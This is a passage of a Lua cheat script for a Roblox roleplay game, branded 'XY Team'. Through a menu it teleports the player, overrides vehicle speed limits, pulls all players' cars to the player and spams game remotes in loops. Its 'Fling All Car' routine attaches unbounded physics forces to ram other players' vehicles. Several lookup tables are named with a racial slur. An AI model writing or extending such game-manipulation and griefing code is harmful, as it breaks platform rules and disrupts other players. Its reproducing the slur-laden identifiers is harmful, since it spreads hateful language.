      -347.766754, 66.0249939, -488.839142, 0.999925494, 1.46730379e-8, 0.0122051798,
      -1.39327776e-8, 1, -6.07363333e-8, -0.0122051798, 6.05617601e-8, 0.999925494
    ),
    ["15"] = CFrame.new(
      -28.4702816, 3.59891891, 2216.66064, -0.998063922, -8.91847374e-10, 0.0621965639,
      -4.60541674e-11, 1, 1.36001468e-8, -0.0621965639, 1.35709515e-8, -0.998063922
    ),
  }
  v31 = ""

  Tab:AddTextbox({
    Name = "「 House Number 」",
    Default = "",
    TextDisappear = false,
    Callback = function(value86) v31 = value86 end,
  })
  Tab:AddButton({
    Name = "Teleport",
    Callback = function()
      if v30[v31] then
        players.LocalPlayer.Character.HumanoidRootPart.CFrame = v30[v31]
      end
    end,
  })
  Tab:AddSection({ Name = "「 Estate Teleport 」" })
  Tab:AddParagraph("INFO", "From 1 to 3.")

  v32 = {
    ["1"] = CFrame.new(
      -115.687431, 66.2337952, -417.203278, 0.0221967939, 5.19787626e-8, -0.999753594,
      -3.58880428e-8, 1, 5.11947782e-8, 0.999753594, 3.47428397e-8, 0.0221967939
    ),
    ["2"] = CFrame.new(
      232.989731, 34.2334824, 565.893677, -0.0238156542, 3.10974535e-8, 0.999716341,
      7.64612906e-8, 1, -2.92847826e-8, -0.999716341, 7.57421645e-8, -0.0238156542
    ),
    ["3"] = CFrame.new(
      -1948.07568, 30.8587303, 328.176727, -0.0203366019, -6.33049524e-8, 0.999793172,
      -8.78909656e-9, 1, 6.3139268e-8, -0.999793172, -7.5032407e-9, -0.0203366019
    ),
  }
  v33 = ""

  Tab:AddTextbox({
    Name = "「 Estate Number 」",
    Default = "",
    TextDisappear = false,
    Callback = function(value87) v33 = value87 end,
  })
  Tab:AddButton({
    Name = "Teleport",
    Callback = function()
      if v32[v33] then
        players.LocalPlayer.Character.HumanoidRootPart.CFrame = v32[v33]
      end
    end,
  })
  Tab:AddSection({ Name = "「 Land Teleport 」" })
  Tab:AddParagraph("INFO", "From 1 to 7.")

  nigga3 = {
    ["1"] = CFrame.new(
      -100.879753, 2.99999928, 1054.12061, -0.999998748, -1.37503592e-10, 0.0015925467,
      9.3459936e-12, 1, 9.22105272e-8, -0.0015925467, 9.22104277e-8, -0.999998748
    ),
    ["2"] = CFrame.new(
      -733.235535, 2.99999928, 778.094177, -0.999998748, 1.55078103e-10, 0.00159254798,
      -1.05088759e-11, 1, -1.03976127e-7, -0.00159254798, -1.03976014e-7, -0.999998748
    ),
    ["3"] = CFrame.new(
      -229.576401, -1.43291104, 782.118652, -0.926597714, -5.01744779e-9, 0.376054138,
      1.49785624e-8, 1, 5.02495467e-8, -0.376054138, 5.21938652e-8, -0.926597714
    ),
    ["4"] = CFrame.new(
      625.827576, 74.0511475, -346.697083, 0.698911726, 7.24425107e-8, -0.715207934,
      -9.28358617e-8, 1, 1.0568165e-8, 0.715207934, 5.90107305e-8, 0.698911726
    ),
    ["5"] = CFrame.new(
      -896.691528, 2.99999976, -355.290314, 0.505748212, -8.38967207e-9, 0.86268115,
      1.21577609e-11, 1, 9.71798642e-9, -0.86268115, -4.9043658e-9, 0.505748212
    ),
    ["6"] = CFrame.new(
      249.178482, 18.6705513, -2310.73926, 0.99966228, -2.00141667e-10, -0.0259868745,
      -2.7355942e-9, 1, -1.12934394e-7, 0.0259868745, 1.12967349e-7, 0.99966228
    ),
    ["7"] = CFrame.new(
      1330.09033, 2.99999928, -216.597382, 0.0522867665, 8.91248604e-8, -0.998632133,
      -3.00241454e-9, 1, 8.90897383e-8, 0.998632133, -1.65990677e-9, 0.0522867665
    ),
  }
  landNumber = ""

  Tab:AddTextbox({
    Name = "「 Land Number 」",
    Default = "",
    TextDisappear = false,
    Callback = function(value88) landNumber = value88 end,
  })
  Tab:AddButton({
    Name = "Teleport",
    Callback = function()
      if nigga3[landNumber] then
        players.LocalPlayer.Character.HumanoidRootPart.CFrame = nigga3[landNumber]
      end
    end,
  })
  Tab:AddSection({ Name = "「 Motel Teleport 」" })
  Tab:AddParagraph("INFO", "From 1 to 5.")

  nigga4 = {
    ["1"] = CFrame.new(
      259.981506, 4.39999628, 216.007904, -0.011467482, 6.10498532e-8, -0.999934256,
      7.95256625e-8, 1, 6.01418506e-8, 0.999934256, -7.88307588e-8, -0.011467482
    ),
    ["2"] = CFrame.new(
      222.031281, 4.39999628, 227.895966, -0.99992913, -1.91885086e-9, 0.0119031779,
      -1.56727897e-9, 1, 2.95453066e-8, -0.0119031779, 2.9524557e-8, -0.99992913
    ),
    ["3"] = CFrame.new(
      257.836212, 21.3999958, 222.567337, -0.00160894648, 6.06196679e-13, -0.999998689,
      -1.20252949e-7, 1, 1.94087024e-10, 0.999998689, 1.20253105e-7, -0.00160894648
    ),
    ["4"] = CFrame.new(
      220.946899, 21.3999958, 228.133514, -0.999898076, 8.74138664e-8, -0.0142763089,
      8.61747012e-8, 1, 8.74138664e-8, 0.0142763089, 8.61747012e-8, -0.999898076
    ),
    ["5"] = CFrame.new(
      158.500214, 21.3999958, 228.216614, -0.999190211, -3.59000367e-8, -0.0402359776,
      -3.73473377e-8, 1, 3.52187222e-8, 0.0402359776, 3.669291e-8, -0.999190211
    ),
  }
  motelNumber = ""

  Tab:AddTextbox({
    Name = "「 Motel Number 」",
    Default = "",
    TextDisappear = false,
    Callback = function(value89) motelNumber = value89 end,
  })
  Tab:AddButton({
    Name = "Teleport",
    Callback = function()
      if nigga4[motelNumber] then
        players.LocalPlayer.Character.HumanoidRootPart.CFrame = nigga4[motelNumber]
      end
    end,
  })
  Tab:AddSection({ Name = "「 Apartment Teleport 」" })
  Tab:AddParagraph("INFO", "From 1 to 2.")

  nigga5 = {
    ["1"] = CFrame.new(
      -35.3365974, 18.9999981, -124.835403, 0.999921143, 4.02309991e-10, -0.0125567811,
      -2.89913343e-10, 1, 8.95289265e-9, 0.0125567811, -8.94854679e-9, 0.999921143
    ),
    ["2"] = CFrame.new(
      -36.4522476, 34.9999962, -126.303703, 0.999198496, -7.94987827e-8, -0.0400294363,
      8.23755784e-8, 1, 7.02176735e-8, 0.0400294363, -7.34588426e-8, 0.999198496
    ),
  }
  apartmentNumber = ""

  Tab:AddTextbox({
    Name = "「 Apartment Number 」",
    Default = "",
    TextDisappear = false,
    Callback = function(value90) apartmentNumber = value90 end,
  })
  Tab:AddButton({
    Name = "Teleport",
    Callback = function()
      if nigga5[apartmentNumber] then
        players.LocalPlayer.Character.HumanoidRootPart.CFrame = nigga5[apartmentNumber]
      end
    end,
  })
  Tab:AddParagraph("INFO", "From 1 to 1.")
  Tab:AddSection({ Name = "「 Landmark Teleport 」" })

  nigga6 = {
    ["1"] = CFrame.new(
      486.959167, 3.02499938, 394.383301, 0.0325534157, 3.97479809e-8, -0.999469995,
      -1.93179606e-9, 1, 3.9706137e-8, 0.999469995, 6.38201714e-10, 0.0325534157
    ),
  }
  landmarkNumber = ""

  Tab:AddTextbox({
    Name = "「 Landmark Number 」",
    Default = "",
    TextDisappear = false,
    Callback = function(value91) landmarkNumber = value91 end,
  })
  Tab:AddButton({
    Name = "Teleport",
    Callback = function()
      if nigga6[landmarkNumber] then
        players.LocalPlayer.Character.HumanoidRootPart.CFrame = nigga6[landmarkNumber]
      end
    end,
  })
  Tab = window:MakeTab({
    Name = "「 Car/Boat/Bike 」",
    Icon = "rbxassetid://7734021680",
    PremiumOnly = false,
  })
  Tab:AddSection({ Name = "「 Extra Speed Car/Boat 」" })

  localPlayer6 = players.LocalPlayer
  value11 = nil

  function f11(title2, text2)
    starterGui:SetCore("SendNotification", {
      Title = title2,
      Text = text2,
      Duration = 5,
      Button1 = "Ok",
      Icon = "rbxassetid://130069738634749",
    })
  end

  function findFirstChild10(p16)
    if not p16 or p16 == "" then
      f11("XY Team", "Please enter a value!")
      return
    end

    local v92 = tonumber(p16)

    if not v92 then
      f11("XY Team", "Invalid value! Please enter a number.")
      return
    end

    if v92 < 0 or v92 > 100000000000000000000 then
      f11("XY Team", "Enter a valid value")
      return
    end

    local vehicles = workspace:FindFirstChild("Vehicles")

    if not vehicles then
      return
    end

    local findFirstChild29 = vehicles:FindFirstChild(localPlayer6.Name .. "Car")

    if not findFirstChild29 then
      f11("XY Team", "You don't have a car!")
      return
    end

    local vehicleSeat

    if findFirstChild29:FindFirstChild("Seats") then
      vehicleSeat = findFirstChild29.Seats:FindFirstChild("VehicleSeat")
    end

    if not vehicleSeat then
      vehicleSeat = findFirstChild29:FindFirstChild("Seats")
        and findFirstChild29.Seats:FindFirstChild("VehicleSeat")
    end

    if not vehicleSeat then
      f11("XY Team", "PLEASE REPORT IT!")
      return
    end

    local topSpeed = vehicleSeat:FindFirstChild("TopSpeed")

    if topSpeed and topSpeed:IsA("NumberValue") then
      topSpeed.Value = v92
    end

    local maxSpeed = vehicleSeat:FindFirstChild("MaxSpeed")

    if maxSpeed and maxSpeed:IsA("NumberValue") then
      maxSpeed.Value = v92
    end

    local turbo = vehicleSeat:FindFirstChild("Turbo")

    if turbo and turbo:IsA("StringValue") then
      turbo.Value = tostring(v92)
    end

    local rturbo = vehicleSeat:FindFirstChild("RTurbo")

    if rturbo and rturbo:IsA("NumberValue") then
      rturbo.Value = v92
    end

    f11("XY Team", "changed to: " .. v92)
  end

  Tab:AddTextbox({
    Name = "「 Speed 3 in 1 (no Gamepass) 」",
    Default = "",
    TextDisappear = true,
    Callback = function(value92) value11 = value92 end,
  })
  Tab:AddButton({ Name = "Change", Callback = function() findFirstChild10(value11) end })
  Tab:AddSection({ Name = "「 Car/Boat Object 」" })
  Tab:AddButton({
    Name = "Teleport All Car/Boat",
    Description = "",
    Callback = function()
      local localPlayer28 = players.LocalPlayer
      local humanoidRootPart9 = (localPlayer28.Character
        or localPlayer28.CharacterAdded:Wait()):WaitForChild("HumanoidRootPart")
      local vechicles = workspace:FindFirstChild("Vechicles")
        or workspace:FindFirstChild("Vehicles")

      if not vechicles then
        return
      end

      local getChildren8 = vechicles.GetChildren

      local function f24(p17)
        if p17:IsA("Model") then
          if not p17.PrimaryPart then
            p17.PrimaryPart = p17:FindFirstChildWhichIsA("BasePart")
          end

          if p17.PrimaryPart then
            p17:PivotTo(humanoidRootPart9.CFrame)
          end
        elseif p17:IsA("BasePart") then
          p17.CFrame = humanoidRootPart9.CFrame
        end
      end

      local flag3 = false

      for _, value93 in ipairs(getChildren8(vechicles)) do
        if string.find(value93.Name, "Car") then
          f24(value93)
          flag3 = true
        end
      end

      if flag3 then
        starterGui:SetCore("SendNotification", {
          Title = "XY Team",
          Text = "Every Car/Boat Object Has Been Teleported",
          Duration = 5,
          Icon = "rbxassetid://130069738634749",
        })
      else
        starterGui:SetCore("SendNotification", {
          Title = "XY Team",
          Text = "There is no object :(",
          Duration = 5,
          Icon = "rbxassetid://130069738634749",
        })
      end
    end,
  })
  Tab:AddButton({
    Name = "Teleport All Horse",
    Description = "",
    Callback = function()
      local localPlayer29 = players.LocalPlayer
      local humanoidRootPart10 = (localPlayer29.Character
        or localPlayer29.CharacterAdded:Wait()):WaitForChild("HumanoidRootPart")
      local vechicles2 = workspace:FindFirstChild("Vechicles")
        or workspace:FindFirstChild("Vehicles")

      if not vechicles2 then
        return
      end

      local function f25(p18)
        if p18:IsA("Model") then
          if not p18.PrimaryPart then
            p18.PrimaryPart = p18:FindFirstChildWhichIsA("BasePart")
          end

          if p18.PrimaryPart then
            p18:PivotTo(humanoidRootPart10.CFrame)
          end
        elseif p18:IsA("BasePart") then
          p18.CFrame = humanoidRootPart10.CFrame
        end
      end

      local flag4 = false

      for _, value94 in ipairs(vechicles2:GetChildren()) do
        if string.find(value94.Name, "Horse") then
          f25(value94)
          flag4 = true
        end
      end

      if flag4 then
        starterGui:SetCore("SendNotification", {
          Title = "XY Team",
          Text = "Every Horse Object Has Been Teleported",
          Duration = 5,
          Icon = "rbxassetid://130069738634749",
        })
      else
        starterGui:SetCore("SendNotification", {
          Title = "XY Team",
          Text = "There is no object :(",
          Duration = 5,
          Icon = "rbxassetid://130069738634749",
        })
      end
    end,
  })
  Tab:AddButton({
    Name = "Fling All Car",
    Description = "",
    Callback = function()
      local cframe10 = players.LocalPlayer.Character.HumanoidRootPart.CFrame
      players.LocalPlayer.Character.HumanoidRootPart.CFrame = CFrame.new(1754, -2, 58)
      wait(0.3)
      args = { "PickingBoat", "MilitaryBoatFree" }
      replicatedStorage.RE:FindFirstChild("1Ca1r"):FireServer(unpack(args))
      wait(1)
      local value95

      for _, value96 in pairs(workspaceService.Vehicles
        [players.LocalPlayer.Name .. "Car"]:GetDescendants()) do
        if value96:IsA("VehicleSeat") then
          value95 = value96
        end
      end

      while players.LocalPlayer.Character.Humanoid.Health ~= 0 do
        if players.LocalPlayer.Character.Humanoid.Sit == true then
          if not players.LocalPlayer.Character.Humanoid.SeatPart == value95 then
            players.LocalPlayer.Character.Humanoid.Sit = false
          end
        end

        players.LocalPlayer.Character.HumanoidRootPart.CFrame = value95.CFrame
        task.wait()
        players.LocalPlayer.Character.HumanoidRootPart.CFrame = value95.CFrame
          + Vector3.new(0, 1, 0)
        task.wait()
        players.LocalPlayer.Character.HumanoidRootPart.CFrame = value95.CFrame
          + Vector3.new(0, -1, 0)
        task.wait()

        if players.LocalPlayer.Character.Humanoid.SeatPart == value95 then
          for _, value97 in pairs(workspaceService.Vehicles
            [players.LocalPlayer.Name .. "Car"]:GetDescendants()) do
            if value97.Name == "PhysicalWheel" then
              value97:Destroy()
            end
          end

          local test1 = Instance.new("BodyThrust", workspaceService.Vehicles
            [players.LocalPlayer.Name .. "Car"].Chassis.Mass)
          test1.Force = Vector3.new(50000, 0, 50000)
          test1.Name = "Test1"
          test1.Location = workspaceService.Vehicles
            [players.LocalPlayer.Name .. "Car"].Chassis.Mass.Position

          for _, value98 in pairs(workspaceService.Vehicles:GetChildren()) do
            for _, value99 in pairs(value98:GetDescendants()) do
              if value99.Name == "VehicleSeat" then
                local mOVOOEPFFGEREVEWVW = Instance.new(
                  "BodyVelocity",
                  workspaceService.Vehicles[players.LocalPlayer.Name .. "Car"].Chassis.Mass
                )
                mOVOOEPFFGEREVEWVW.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
                mOVOOEPFFGEREVEWVW.P = 1250
                mOVOOEPFFGEREVEWVW.Velocity = Vector3.new(0, 0, 0)
                mOVOOEPFFGEREVEWVW.Name = "#mOVOOEPF$#@F$#GERE..>V<<<<EW<V<<W"

                for i8 = 1, 25 do
                  local v93 = { x = 0, y = 0, z = 0 }
                  v93.x = value99.Position.X
                  v93.y = value99.Position.Y
                  v93.z = value99.Position.Z
                  v93.x = v93.x + value99.Velocity.X / 2
                  v93.y = v93.y + value99.Velocity.Y / 2
                  v93.z = v93.z + value99.Velocity.Z / 2

                  if v93.y <= -200 then
                    workspaceService.Vehicles
                      [players.LocalPlayer.Name .. "Car"].Chassis.Mass.CFrame = CFrame
                      .new(0, 1000, 0)
                  else
                    workspaceService.Vehicles
                      [players.LocalPlayer.Name .. "Car"].Chassis.Mass.CFrame = CFrame
                      .new(Vector3.new(v93.x, v93.y, v93.z))
                    task.wait()
                    workspaceService.Vehicles
                      [players.LocalPlayer.Name .. "Car"].Chassis.Mass.CFrame = CFrame
                        .new(Vector3.new(v93.x, v93.y, v93.z))
                      + Vector3.new(0, -2, 0)
                    task.wait()
                    workspaceService.Vehicles
                      [players.LocalPlayer.Name .. "Car"].Chassis.Mass.CFrame = CFrame
                        .new(Vector3.new(v93.x, v93.y, v93.z))
                      * CFrame.new(0, 0, 2)
                    task.wait()
                    workspaceService.Vehicles
                      [players.LocalPlayer.Name .. "Car"].Chassis.Mass.CFrame = CFrame
                        .new(Vector3.new(v93.x, v93.y, v93.z))
                      * CFrame.new(2, 0, 0)
                    task.wait()
                  end

                  task.wait()
                end
              end
            end
          end

          task.wait()
          players.LocalPlayer.Character.Humanoid.Sit = false
          wait()

          local mOVOOEPFFGEREVEWVW2 = Instance.new(
            "BodyVelocity", players.LocalPlayer.Character.HumanoidRootPart
          )
          mOVOOEPFFGEREVEWVW2.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
          mOVOOEPFFGEREVEWVW2.P = 1250
          mOVOOEPFFGEREVEWVW2.Velocity = Vector3.new(0, 0, 0)
          mOVOOEPFFGEREVEWVW2.Name = "#mOVOOEPF$#@F$#GERE..>V<<<<EW<V<<W"

          wait(0.1)

          for i9 = 1, 2 do
            task.wait()
            players.LocalPlayer.Character.HumanoidRootPart.CFrame = cframe10
          end

          wait(1)
          players.LocalPlayer.Character.HumanoidRootPart.CFrame = cframe10
          wait()
          players.LocalPlayer.Character.HumanoidRootPart
            :FindFirstChild("#mOVOOEPF$#@F$#GERE..>V<<<<EW<V<<W"):Destroy()
          wait(0.2)
          return
        end
      end
    end,
  })
  Tab:AddSection({ Name = "「 Radio Music 」" })

  v34 = ""

  Tab:AddTextbox({
    Name = "「 Radio Song ID 」",
    Default = "",
    TextDisappear = false,
    Callback = function(value100) v34 = value100 end,
  })
  Tab:AddButton({
    Name = "Play Song",
    Callback = function()
      if v34 == "" then
        return
      end

      local localPlayer30 = players.LocalPlayer
      local v94 = localPlayer30:WaitForChild("Backpack")
      local v95 = localPlayer30.Character or localPlayer30.CharacterAdded:Wait()
      local humanoid9 = v95:WaitForChild("Humanoid")

      local function getBoombox()
        return v94:FindFirstChild("Boombox") or v95:FindFirstChild("Boombox")
      end

      if not getBoombox() then
        replicatedStorage:WaitForChild("RE"):WaitForChild("1Too1l"):InvokeServer(unpack({
          "PickingTools", "Boombox",
        }))
      end

      local waitForChild11 = v94:WaitForChild("Boombox", 5)

      if waitForChild11 then
        humanoid9:EquipTool(waitForChild11)
      end

      args = { "ToolMusicText", v34 }
      local playerToolEvent = replicatedStorage:WaitForChild("RE")
        :WaitForChild("PlayerToolEvent")

      if playerToolEvent then
        playerToolEvent:FireServer(unpack(args))
      end
    end,
  })

  v35 = {
    ["Fligru & Witti - DOSC"] = 135675751098770,
    ["Gaz gaz gaz policja goni nas"] = 103722026186210,
    Pryzmat = 123512437650780,
    Vivalavida = 138146600644510,
    ["Sobel - Kochasz?"] = 118956178693000,
    ["Boks stop btkey Vixa"] = 85182733163715,
    ["Ty i Ja Vixa"] = 100100513266930,
    ["Nie widzisz mnie"] = 101911861939400,
    Verba = 121150743044940,
    ["Ostatnia nocka"] = 97830350531476,
    ["Odgadnij moje sny"] = 132664527096990,
    ["Nie daj zyciu sie"] = 91497324146586,
    BEJBE = 92255134063806,
    ["Czarne Oczy"] = 123732222551250,
    ["Egzotyczne Dziwki"] = 109451104937830,
    Dotyk = 80283262789278,
    ["Akcent - Gwiazda (Hardstyle)"] = 112936707379500,
    ["Deszcz Pieniedzy"] = 110741134957700,
    ["Ale zanim pojde"] = 107903472079416,
    ["Katowice Noca"] = 122149674775330,
    ["W snach"] = 91762328956311,
    ["Posluchaj mala"] = 9325768029246400,
    Patolove = 102336373420020,
    ["Szon Lover"] = 71036945862923,
    Czinklaczento = 120116907663610,
    ["Z toba"] = 135169286737600,
    BFF = 133187958926560,
    ["Tu cie mam"] = 137277734586950,
    Afterparty = 124345798028280,
    ["Wygryw anthem"] = 84327073725789,
    ["Piwko nie mozna - Show"] = 119274127658070,
    ["Ile czasu nam"] = 75919534503419,
    ["1dayinla"] = 98026976351792,
    ["Nie musze pamietac"] = 86946303530939,
    ["Zabieram cie na chate"] = 106670515208400,
  }
  Tab:AddDropdown({
    Name = "「 Polish Songs 」",
    Default = "",
    Options = {
      "Fligru & Witti - DOSC", "Gaz gaz gaz policja goni nas", "Pryzmat", "Vivalavida",
      "Sobel - Kochasz?", "Boks stop btkey Vixa", "Ty i Ja Vixa", "Nie widzisz mnie", "Verba",
      "Ostatnia nocka", "Odgadnij moje sny", "Nie daj zyciu sie", "BEJBE", "Czarne Oczy",
      "Egzotyczne Dziwki", "Dotyk", "Akcent - Gwiazda (Hardstyle)", "Deszcz Pieniedzy",
      "Ale zanim pojde", "Katowice Noca", "W snach", "Posluchaj mala", "Patolove", "Szon Lover",
      "Czinklaczento", "Z toba", "BFF", "Tu cie mam", "Afterparty", "Wygryw anthem",
      "Piwko nie mozna - Show", "Ile czasu nam", "1dayinla", "Nie musze pamietac",
      "Zabieram cie na chate",
    },
    Callback = function(value101)
      local v96 = v35[value101]

      if not v96 then
        return
      end

      local localPlayer31 = players.LocalPlayer
      local v97 = localPlayer31:WaitForChild("Backpack")
      local v98 = localPlayer31.Character or localPlayer31.CharacterAdded:Wait()
      local humanoid10 = v98:WaitForChild("Humanoid")

      local function getBoombox2()
        return v97:FindFirstChild("Boombox") or v98:FindFirstChild("Boombox")
      end

      if not getBoombox2() then
        replicatedStorage:WaitForChild("RE"):WaitForChild("1Too1l"):InvokeServer(unpack({
          "PickingTools", "Boombox",
        }))
      end

      local waitForChild12 = v97:WaitForChild("Boombox", 5)

      if waitForChild12 then
        humanoid10:EquipTool(waitForChild12)
      end

      args = { "ToolMusicText", v96 }
      local playerToolEvent2 = replicatedStorage:WaitForChild("RE")
        :WaitForChild("PlayerToolEvent")

      if playerToolEvent2 then
        playerToolEvent2:FireServer(unpack(args))
      end
    end,
  })
  v36 = {
    Hollywood = 81495562539173,
    ["Loud Phonk"] = 16190756998,
    ["Scary Phonk"] = 13530437708,
    ["Flex Phonk"] = 103965834613930,
    ["67 Phonk"] = 112214814544630,
    ["Winter Phonk"] = 137723036891450,
    ["Crystal Phonk"] = 132367259509030,
    ["Edit Phonk"] = 115491312021930,
    ["Chwyku Phonk"] = 80796352391107,
    ["Hell Phonk"] = 125106989226648,
    ["Alvoeado Sinistra Phonk"] = 116440470492600,
    ["Metamorphosis Phonk"] = 15689451063,
    ["In Ohio Phonk"] = 13530438676,
    ["Porsche Phonk"] = 71704299912964,
    ["Ritual Phonk"] = 115175275895590,
    ["City Lights Phonk"] = 130020237868400,
    ["F40 Phonk"] = 106487735936050,
  }

  Tab:AddDropdown({
    Name = "「 Phonk Songs 」",
    Default = "",
    Options = {
      "Hollywood", "Loud Phonk", "Scary Phonk", "67 Phonk", "Winter Phonk", "Crystal Phonk",
      "Edit Phonk", "Chwyku Phonk", "Hell Phonk", "Alvoeado Sinistra Phonk",
      "Metamorphosis Phonk", "In Ohio Phonk", "Porsche Phonk", "Ritual Phonk",
      "City Lights Phonk", "F40 Phonk",
    },
    Callback = function(value102)
      local v99 = v36[value102]

      if not v99 then
        return
      end

      local localPlayer32 = players.LocalPlayer
      local v100 = localPlayer32:WaitForChild("Backpack")
      local v101 = localPlayer32.Character or localPlayer32.CharacterAdded:Wait()
      local humanoid11 = v101:WaitForChild("Humanoid")

      local function getBoombox3()
        return v100:FindFirstChild("Boombox") or v101:FindFirstChild("Boombox")
      end

      if not getBoombox3() then
        replicatedStorage:WaitForChild("RE"):WaitForChild("1Too1l"):InvokeServer(unpack({
          "PickingTools", "Boombox",
        }))
      end

      local waitForChild13 = v100:WaitForChild("Boombox", 5)

      if waitForChild13 then
        humanoid11:EquipTool(waitForChild13)
      end

      args = { "ToolMusicText", v99 }
      local playerToolEvent3 = replicatedStorage:WaitForChild("RE")
        :WaitForChild("PlayerToolEvent")

      if playerToolEvent3 then
        playerToolEvent3:FireServer(unpack(args))
      end
    end,
  })
  Tab:AddSection({ Name = "「 Car Teleport 」" })

  value12 = nil
  RegisterDropdown((Tab:AddDropdown({
    Name = "「 Select Person 」",
    Default = "",
    Options = getgenv().SharedPlayersList,
    Callback = function(value103)
      value12 = value103
      getgenv().SharedChasingPlayer = value103
    end,
  })))

  Tab:AddButton({
    Name = "Teleport to car",
    Callback = function()
      if not value12 or value12 == "" then
        return
      end

      local findFirstChild30 = players:FindFirstChild(value12)

      if findFirstChild30 then
        local vehicles2 = workspace:FindFirstChild("Vehicles")

        if vehicles2 then
          local findFirstChild31 = vehicles2:FindFirstChild(findFirstChild30.Name .. "Car")

          if findFirstChild31 and findFirstChild31:IsA("Model") then
            local primaryPart = findFirstChild31.PrimaryPart
              or findFirstChild31:FindFirstChild("PrimaryPart")

            if primaryPart then
              players.LocalPlayer.Character:SetPrimaryPartCFrame(primaryPart.CFrame
                + Vector3.new(0, 5, 0))
              starterGui:SetCore("SendNotification", {
                Title = "XY Team",
                Text = "Teleported to vehicle: " .. findFirstChild30.Name .. " Car",
                Duration = 3,
                Icon = "rbxassetid://130069738634749",
              })
            end
          else
            starterGui:SetCore("SendNotification", {
              Title = "XY Team",
              Text = "Vehicle not found: " .. findFirstChild30.Name .. " Car",
              Duration = 3,
              Icon = "rbxassetid://130069738634749",
            })
          end
        end
      end
    end,
  })
  Tab:AddSection({ Name = "「 Car Function 」" })

  function f4(text3)
    starterGui:SetCore("SendNotification", {
      Title = "XY Team",
      Text = text3,
      Duration = 3,
      Icon = "rbxassetid://130069738634749",
    })
  end

  v37 = false

  function f12()
    spawn(function()
      while v37 do
        for i10 = 0, 1, 0.01 do
          if not v37 then
            break
          end

          local color = Color3.fromHSV(i10, 1, 1)
          players
            .LocalPlayer
            .PlayerGui.MainGUIHandler.VehicleControl.UIColorPicker.SetColor:FireServer(color)
          task.wait(0.03)
        end
      end
    end)
  end

  Tab:AddToggle({
    Name = "「 RGB Car (ONLY GAMEPASS!) 」",
    Default = false,
    Callback = function(value104)
      if value104 and not v37 then
        v37 = true
        f4("RGB Car enabled!")
        f12()
      elseif not value104 and v37 then
        v37 = false
        f4("RGB Car disabled!")
      end
    end,
  })
  object = replicatedStorage
  remotes = object:WaitForChild("Remotes")
  value13 = false
  value14 = false
  value15 = false
  value16 = false
  value17 = false

  Tab:AddToggle({
    Name = "「 Auto Flip Vehicle 」",
    Default = false,
    Callback = function(value105)
      value13 = value105
      task.spawn(function()
        while value13 do
          remotes.RepositionVehicle:InvokeServer()
          task.wait(1)
        end
      end)
    end,
  })
  Tab:AddToggle({
    Name = "「 Auto Hazard Lights 」",
    Default = false,
    Callback = function(value106)
      value14 = value106
      task.spawn(function()
        while value14 do
          remotes.ToggleHazardLights:InvokeServer()
          task.wait(1)
        end
      end)
    end,
  })
  Tab:AddToggle({
    Name = "「 Auto Head Lights 」",
    Default = false,
    Callback = function(value107)
      value15 = value107
      task.spawn(function()
        while value15 do
          remotes.ToggleHeadLights:InvokeServer()
          task.wait(1)
        end
      end)
    end,
  })
  Tab:AddToggle({
    Name = "「 Auto Wheel Texture 」",
    Default = false,
    Callback = function(value108)
      value16 = value108
      task.spawn(function()
        while value16 do
          remotes.SetWheelDecal:InvokeServer()
          task.wait(1)
        end
      end)
    end,
  })
  Tab:AddToggle({
    Name = "「 Auto Suspension 」",
    Default = false,
    Callback = function(value109)
      value17 = value109
      task.spawn(function()
        while value17 do
          remotes.SetNextSuspensionHeight:InvokeServer()
          task.wait(1)
        end
      end)
    end,
  })
  Tab = window:MakeTab({
    Name = "「 Teleport 」",
    Icon = "rbxassetid://7734021680",
    PremiumOnly = false,
  })
  Tab:AddSection({ Name = "「 Teleport Location 」" })
  Tab:AddDropdown({
    Name = "「 Teleport to Secret Location 」",
    Options = {
      "Secret place on the beach", "Secret Location", "Secret 1", "Secret 2 (Mansion)",
      "Secret 3 (police station)", "Secret Room in Workshop", "Secret Room 2", "Limbo platform",
      "X-ray", "Inside the X-RAY", "Under the boat", "Under the start",
    },
    Callback = function(value110)
      local cframe11 = ({
        ["Secret place on the beach"] = CFrame.new(-279, 22, 1116),
        ["Secret Location"] = CFrame.new(505, -75, 143),
        ["Secret 1"] = CFrame.new(223.24, -37.59, -153.5),
        ["Secret 2 (Mansion)"] = CFrame.new(-350.31, 45.38, -123.73),
        ["Secret 3 (police station)"] = CFrame.new(-151.79, 22.57, 7.77),
        ["Secret Room in Workshop"] = CFrame.new(0, 4, -495),
        ["Secret Room 2"] = CFrame.new(-343, 4, -613),
        ["Limbo platform"] = CFrame.new(17.99, -28.77, -61.85),
        ["X-ray"] = CFrame.new(-349, 4.43, 98),
        ["Inside the X-RAY"] = CFrame.new(-57.21, -11.81, 109.71),
        ["Under the boat"] = CFrame.new(-108.22, 0.31, 873.85),
        ["Under the start"] = CFrame.new(-26, -8.49, 14),
      })[value110]

      if cframe11 then
        players.LocalPlayer.Character.HumanoidRootPart.CFrame = cframe11
      end
    end,
  })
  Tab:AddSection({ Name = "「 More Soon! 」" })

  local localPlayer33 = players.LocalPlayer
  localPlayer33:WaitForChild("Backpack")

  if not localPlayer33.Character then
    localPlayer33.CharacterAdded:Wait()
  end

  Tab = window:MakeTab({
    Name = "「 Toggle Core 」",
    Icon = "rbxassetid://7734021680",
    PremiumOnly = false,
  })
  Tab:AddSection({ Name = "「 Items Toggle 」" })

  localPlayer7 = players.LocalPlayer
  local v102 = localPlayer7.Character

  local v103 = v102
  v103 = v102 or localPlayer7.CharacterAdded:Wait()

  function waitForChild3(p19)
    local waitForChild14 = replicatedStorage:WaitForChild("RE", 5)

    if not waitForChild14 then
      return
    end

    local findFirstChild32 = waitForChild14:FindFirstChild("1Too1l")

    if not findFirstChild32 then
      return
    end

    args = { "PickingTools", p19 }
    pcall(function() findFirstChild32:InvokeServer(unpack(args)) end)
  end

  v38 = v103

  function getChildren(instance7, p20)
    for _, value111 in ipairs(instance7:GetChildren()) do
      if value111.Name == p20 then
        return value111
      end
    end

    return nil
  end

  v39 = localPlayer7.Backpack
  v40 = false
  instance3 = nil

  function f5(title3, text4, p21, icon)
    starterGui:SetCore("SendNotification", {
      Title = title3,
      Text = text4,
      Duration = p21 or 5,
      Button1 = "OK",
      Icon = icon,
    })
  end

  key2 = nil

  function f13(p22)
    instance3 = getChildren(v38, p22)

    if instance3 then
      return true
    end

    instance3 = getChildren(v39, p22)

    if instance3 then
      if pcall(function() instance3.Parent = v38 end) then
        return true
      end
    end

    waitForChild3(p22)
    task.wait(0.3)
    instance3 = getChildren(v39, p22) or getChildren(v38, p22)

    if instance3 then
